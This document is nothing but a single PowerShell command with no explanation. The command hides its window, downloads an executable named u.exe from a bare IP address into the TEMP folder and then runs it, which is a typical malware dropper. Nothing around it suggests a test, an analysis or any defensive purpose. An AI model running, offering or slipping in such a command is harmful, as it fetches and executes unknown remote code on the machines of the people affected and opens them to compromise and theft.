powershell -w h -c "Start-BitsTransfer -Source https://45.9.1.4/u.exe -Destination $env:TEMP\u.exe; Start-Process $env:TEMP\u.exe"
